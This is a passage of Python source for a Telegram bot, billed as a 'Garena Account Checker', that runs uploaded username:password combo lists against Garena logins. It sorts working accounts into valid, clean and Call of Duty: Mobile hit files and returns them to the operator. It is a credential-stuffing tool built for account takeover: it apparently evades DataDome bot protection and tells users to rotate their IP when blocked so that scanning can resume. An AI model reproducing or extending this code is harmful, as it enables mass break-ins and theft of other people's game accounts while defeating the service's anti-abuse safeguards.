            await update.message.reply_text("❌ The file contains no valid `username:password` lines.")
            return ConversationHandler.END

        # Create results directory
        date = datetime.now().strftime("%Y%m%d_%H%M%S")
        scan_dir = f"scan_{chat_id}_{date}"
        os.makedirs(scan_dir, exist_ok=True)
        
        context.user_data['is_scanning'] = True
        context.user_data['accounts'] = accounts
        context.user_data['current_index'] = 0
        context.user_data['stats'] = {
            "successful": 0, "ip_blocked": 0, "clean": 0, 
            "not_clean": 0, "failed": 0, "checked": 0, "with_codm": 0
        }
        context.user_data['start_time'] = time.time()
        context.user_data['scan_dir'] = scan_dir
        context.user_data['is_waiting_for_ip'] = False
        context.user_data['files'] = {
            "success": os.path.join(scan_dir, f"valid_{date}.txt"),
            "clean": os.path.join(scan_dir, f"clean_{date}.txt"),
            "not_clean": os.path.join(scan_dir, f"notclean_{date}.txt"),
            "with_codm": os.path.join(scan_dir, f"with_codm_{date}.txt")
        }

        # Delete processing message
        await context.bot.delete_message(chat_id=chat_id, message_id=processing_msg.message_id)
        
        status_message = await update.message.reply_text(
            f"✅ *File loaded successfully!*\n\n"
            f"📊 Total accounts: `{len(accounts)}`\n"
            f"🔄 Auto IP change detection: *ENABLED*\n\n"
            f"Starting scan...",
            parse_mode=ParseMode.MARKDOWN
        )
        context.user_data['status_message_id'] = status_message.message_id
        
        # Start the scan in a background thread
        threading.Thread(target=run_auto_scan, args=(context, chat_id), daemon=True).start()
        
    except Exception as e:
        logger.error(f"Error processing file: {e}")
        await update.message.reply_text(f"❌ Error processing file: {str(e)}")
    
    return ConversationHandler.END


def run_auto_scan(context: CallbackContext, chat_id: int):
    """
    Run the automatic scan in a background thread with IP change detection.
    """
    user_data = context.dispatcher.user_data.get(chat_id, {})
    
    if not user_data.get('is_scanning'):
        return
    
    accounts = user_data.get('accounts', [])
    stats = user_data.get('stats', {})
    files = user_data.get('files', {})
    ip_detector = IPDetector()
    datadome_manager = DataDomeManager()
    
    for index, acc in enumerate(accounts):
        # Check if scan was stopped
        if not user_data.get('is_scanning'):
            break
        
        user_data['current_index'] = index
        username, password = acc.rsplit(':', 1)
        
        # Check account with auto-retry on IP block
        status, message = check_account_logic(username, password, retry_on_ip_block=True, datadome_manager=datadome_manager)
        
        # Handle IP block with auto-wait
        while status == "IP_BLOCKED":
            stats['ip_blocked'] += 1
            user_data['stats'] = stats
            user_data['is_waiting_for_ip'] = True
            
            # Update progress to show waiting status
            update_scan_progress(context, chat_id)
            
            # Notify about IP block
            context.bot.send_message(
                chat_id,
                f"🛑 *IP BLOCKED DETECTED!*\n\n"
                f"Account: `{username}`\n"
                f"Progress: `{index + 1}/{len(accounts)}`\n\n"
                f"⏳ *Waiting for IP change...*\n"
                f"💡 *Tips to change IP:*\n"
                f"   • Toggle Airplane Mode (Mobile Data)\n"
                f"   • Use a VPN\n"
                f"   • Restart your router\n\n"
                f"🔄 The scan will resume *automatically* once your IP changes.",
                parse_mode=ParseMode.MARKDOWN
            )
            
            # Wait for IP change
            original_ip = ip_detector.get_current_ip()
            if ip_detector.wait_for_ip_change(original_ip, check_interval=IP_CHECK_INTERVAL, max_wait_time=MAX_IP_WAIT_TIME):
                # IP changed, retry the same account
                context.bot.send_message(
                    chat_id,
                    f"✅ *IP CHANGED!*\n\n"
                    f"Resuming scan...\n"
                    f"Retrying `{username}`...",
                    parse_mode=ParseMode.MARKDOWN
                )
                status, message = check_account_logic(username, password, retry_on_ip_block=False, datadome_manager=datadome_manager)
                user_data['is_waiting_for_ip'] = False
            else:
                context.bot.send_message(
                    chat_id,
                    f"❌ *IP DID NOT CHANGE* after {MAX_IP_WAIT_TIME // 60} minutes.\n\n"
                    f"Please manually change your IP and use `/continue` to resume the scan.",
                    parse_mode=ParseMode.MARKDOWN
                )
                user_data['is_waiting_for_ip'] = False
                return  # Stop scan until manual continue
        
        # Process result
        if status == "SUCCESS":
            stats['successful'] += 1
            is_clean = "CLEAN" in message.upper()
            stats['clean' if is_clean else 'not_clean'] += 1
            has_codm = "Call of Duty: Mobile" in message and "No CODM" not in message
            if has_codm:
                stats['with_codm'] = stats.get('with_codm', 0) + 1
            
            context.bot.send_message(chat_id, message, parse_mode=ParseMode.MARKDOWN)
            
            # Save to files
            with open(files["success"], 'a', encoding='utf-8') as f:
                f.write(f"{acc}\n")
            with open(files["clean" if is_clean else "not_clean"], 'a', encoding='utf-8') as f:
                f.write(f"{acc}\n")
            if has_codm and 'with_codm' in files:
                with open(files["with_codm"], 'a', encoding='utf-8') as f:
                    f.write(f"{acc}\n")
        else:
            stats['failed'] += 1
            if "does not exist" not in message.lower():
                context.bot.send_message(chat_id, message, parse_mode=ParseMode.MARKDOWN)
        
        stats['checked'] += 1
        user_data['stats'] = stats
        
        # Update progress every 5 accounts
        if (index + 1) % 5 == 0 or (index + 1) >= len(accounts):
            update_scan_progress(context, chat_id)
        
        # Small delay between checks to avoid rate limiting
        time.sleep(ACCOUNT_CHECK_DELAY)
    
    # Scan finished
    finish_scan(context, chat_id)


def update_scan_progress(context: CallbackContext, chat_id: int):
    """Update the scan progress message."""
    user_data = context.dispatcher.user_data.get(chat_id, {})
    if not user_data:
        return
    
    stats = user_data.get('stats', {})
    accounts = user_data.get('accounts', [])
    current = user_data.get('current_index', 0)
    is_waiting = user_data.get('is_waiting_for_ip', False)
    
    waiting_status = " ⏳ [WAITING FOR IP CHANGE]" if is_waiting else ""
    
    # Calculate ETA
    elapsed = time.time() - user_data.get('start_time', time.time())
    remaining = len(accounts) - stats['checked']
    if stats['checked'] > 0:
        rate = stats['checked'] / elapsed if elapsed > 0 else 0
        eta = remaining / rate if rate > 0 else 0
        if eta > 3600:
            eta_str = f"{eta/3600:.1f}h"
        elif eta > 60:
            eta_str = f"{eta/60:.1f}m"
        else:
            eta_str = f"{eta:.0f}s"
    else:
        eta_str = "calculating..."
    
    status_text = (
        f"⚙️ *SCAN PROGRESS*{waiting_status}\n"
        f"┌─────────────────────────┐\n"
        f"│ 📊 `{stats['checked']}/{len(accounts)}` accounts checked\n"
        f"│ ✅ Valid: `{stats['successful']}`\n"
        f"│ ❌ Failed: `{stats['failed']}`\n"
        f"│ 🧼 Clean: `{stats['clean']}`\n"
        f"│ 🧪 Not Clean: `{stats['not_clean']}`\n"
        f"│ 🎮 With CODM: `{stats.get('with_codm', 0)}`\n"
        f"│ 🚫 IP Blocks: `{stats.get('ip_blocked', 0)}`\n"
        f"│ ⏱️ ETA: `{eta_str}`\n"
        f"└─────────────────────────┘"
    )
    
    if 'status_message_id' in user_data:
        try:
            context.bot.edit_message_text(
                chat_id=chat_id, 
                message_id=user_data['status_message_id'], 
                text=status_text, 
                parse_mode=ParseMode.MARKDOWN
            )
        except Exception:
            # Message might have been deleted, send new one
            msg = context.bot.send_message(chat_id, status_text, parse_mode=ParseMode.MARKDOWN)
            user_data['status_message_id'] = msg.message_id
    else:
        msg = context.bot.send_message(chat_id, status_text, parse_mode=ParseMode.MARKDOWN)
        user_data['status_message_id'] = msg.message_id


async def continue_scan(update: Update, context: CallbackContext):
    """Manually continue the scan (fallback if auto-detect fails)."""
    chat_id = update.effective_chat.id
    user_data = context.user_data
    
    if not user_data.get('is_scanning'):
        await update.message.reply_text(
            "❌ No active scan to continue.\n\nStart one with `/checkfile`.",
            parse_mode=ParseMode.MARKDOWN
        )
        return
    
    if not user_data.get('is_waiting_for_ip'):
        await update.message.reply_text(
            "✅ Scan is already running.\n\nNo need to manually continue.",
            parse_mode=ParseMode.MARKDOWN
        )
        return
    
    await update.message.reply_text(
        "✅ *Manual resume requested!*\n\n"
        "Continuing scan from where it stopped...",
        parse_mode=ParseMode.MARKDOWN
    )
    user_data['is_waiting_for_ip'] = False
    
    # Restart the scan thread
    threading.Thread(target=run_auto_scan, args=(context, chat_id), daemon=True).start()


async def stop_scan(update: Update, context: CallbackContext):
    """Stop the current scan."""
    chat_id = update.effective_chat.id
    
    if not context.user_data.get('is_scanning'):
        await update.message.reply_text(
            "❌ No active scan to stop.\n\nStart one with `/checkfile`.",
            parse_mode=ParseMode.MARKDOWN
        )
        return
    
    context.user_data['is_scanning'] = False
    context.user_data['is_waiting_for_ip'] = False
    
    finish_scan(context, chat_id)
    await update.message.reply_text(
        "🛑 *Scan stopped by user.*\n\n"
        "Results have been saved and sent.",
        parse_mode=ParseMode.MARKDOWN
    )
    return ConversationHandler.END


def finish_scan(context: CallbackContext, chat_id: int):
    """Helper function to conclude a scan session."""
    user_data = context.dispatcher.user_data.get(chat_id)
    if not user_data:
        return

    stats = user_data.get('stats', {})
    total_time = time.time() - user_data.get('start_time', time.time())

    summary_text = f"""
🏁 *SCAN COMPLETED* 🏁

┌─────────────────────────────────┐
│ 📊 *STATISTICS*                  │
├─────────────────────────────────┤
│ Total Checked: `{stats.get('checked', 0)}`        │
│ ✅ Valid Hits: `{stats.get('successful', 0)}`        │
│ ❌ Failed/Invalid: `{stats.get('failed', 0)}`        │
│ 🧼 Clean Accounts: `{stats.get('clean', 0)}`        │
│ 🧪 Not Clean: `{stats.get('not_clean', 0)}`        │
│ 🎮 With CODM: `{stats.get('with_codm', 0)}`        │
│ 🚫 IP Blocks: `{stats.get('ip_blocked', 0)}`        │
├─────────────────────────────────┤
│ ⏱️ Total Time: `{int(total_time)} seconds`    │
└─────────────────────────────────┘

📁 *Results files have been sent below.*
"""
    context.bot.send_message(chat_id, summary_text, parse_mode=ParseMode.MARKDOWN)

    # Send result files
    for key, file_path in user_data.get('files', {}).items():
        if os.path.exists(file_path) and os.path.getsize(file_path) > 0:
            with open(file_path, 'rb') as f:
                context.bot.send_document(
                    chat_id=chat_id, 
                    document=f, 
                    filename=os.path.basename(file_path),
                    caption=f"📄 {key.replace('_', ' ').title()} results"
                )
    
    # Clean up scan directory
    try:
        shutil.rmtree(user_data.get('scan_dir', ''))
    except Exception as e:
        logger.error(f"Could not remove scan directory: {e}")

    user_data.clear()


async def error_handler(update: Update, context: CallbackContext) -> None:
    """Handle errors to prevent bot crashes."""
    logger.error(f'Update "{update}" caused error "{context.error}"')
    
    # Try to notify user about error
    if update and update.effective_chat:
        try:
            await context.bot.send_message(
                chat_id=update.effective_chat.id,
                text=f"⚠️ An error occurred: `{str(context.error)[:100]}`\n\nPlease try again or contact support.",
                parse_mode=ParseMode.MARKDOWN
            )
        except Exception:
            pass


# ==================== MAIN FUNCTION ====================

def main():
    """Start the Telegram bot."""
    
    # Validate configuration
    if not TELEGRAM_BOT_TOKEN or "YOUR_BOT_TOKEN_HERE" in TELEGRAM_BOT_TOKEN:
        print("\n" + "=" * 60)
        print("❌ FATAL ERROR: Please set your TELEGRAM_BOT_TOKEN")
        print("=" * 60)
        print("\n1. Go to @BotFather on Telegram")
        print("2. Create a new bot with /newbot")
        print("3. Copy the bot token")
        print("4. Paste it in the script: TELEGRAM_BOT_TOKEN = 'your_token_here'")
        print("\n" + "=" * 60)
        sys.exit(1)
    
    if not AUTHORIZED_USER_IDS:
        print("\n" + "=" * 60)
        print("⚠️  WARNING: No AUTHORIZED_USER_IDS set!")
        print("=" * 60)
        print("\nAnyone can use this bot. To restrict access:")
        print("1. Message @userinfobot on Telegram to get your ID")
        print("2. Add your ID to AUTHORIZED_USER_IDS list")
        print("3. Example: AUTHORIZED_USER_IDS = [123456789]")
        print("\n" + "=" * 60)
    
    # Create application
    application = Application.builder().token(TELEGRAM_BOT_TOKEN).build()

    # Add command handlers
    application.add_handler(CommandHandler("start", start))
    application.add_handler(CommandHandler("check", check_single_account))
    application.add_handler(CommandHandler("continue", continue_scan))
    application.add_handler(CommandHandler("stop", stop_scan))
    
    # Add conversation handler for file upload
    conv_handler = ConversationHandler(
        entry_points=[CommandHandler('checkfile', check_file_start)],
        states={
            UPLOAD_FILE: [MessageHandler(filters.Document.ALL, handle_file_upload)],
        },
        fallbacks=[CommandHandler('stop', stop_scan)],
    )
    application.add_handler(conv_handler)
    
    # Add error handler
    application.add_error_handler(error_handler)

    # Start the bot
    print("\n" + "=" * 60)
    print("🤖 GARENA ACCOUNT CHECKER BOT STARTED")
    print("=" * 60)
    print(f"📡 Bot is running...")
    print(f"⚡ Auto IP Change Detection: ENABLED")
    print(f"📁 Results will be saved per scan")
    print(f"\nPress Ctrl+C to stop")
    print("=" * 60 + "\n")
    
    # Run the bot
    application.run_polling()


if __name__ == '__main__':
    try:
        main()
    except KeyboardInterrupt:
        print("\n\n🛑 Bot stopped by user")
        sys.exit(0)
    except Exception as e:
        print(f"\n❌ Fatal error: {e}")
        sys.exit(1)